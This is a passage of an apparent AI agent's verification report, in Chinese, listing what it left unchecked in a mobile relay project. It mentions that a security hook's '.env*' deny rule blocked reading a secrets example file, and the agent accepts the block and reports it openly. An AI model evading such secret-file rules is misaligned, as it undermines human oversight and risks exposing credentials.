- **没查**：iOS / Android 真机与 iOS 模拟器上的原生 UI 运行时交互、锁屏通知真机实收表现、面容 ID 系统弹窗真机交互及硬件钥匙串实机读写（遵守本次任务约束：不启动 iOS 模拟器、不碰真手机、不碰本机 Keychain）。
- **没查**：线上真实官方中继服务器、DNS / TLS 证书配置、云防火墙与 APNs / FCM 线上生产凭据连通性（遵守本次任务约束：不连任何线上服务器，`OFFICIAL_RELAY_URL` 当前也尚未填入仓库）。
- **没查**：`packages/mobile-relay/.env.official.example` 文件原文（调用读文件工具时被会话安全钩子按 `.env*` 规则拦截；已通过 [OFFICIAL.md](../../../packages/mobile-relay/OFFICIAL.md) 与 [docker-compose.official.yml](../../../packages/mobile-relay/docker-compose.official.yml) 核对了全部环境变量项，且在 Git 历史无过滤扫描中确认仓库未混入真实密钥）。
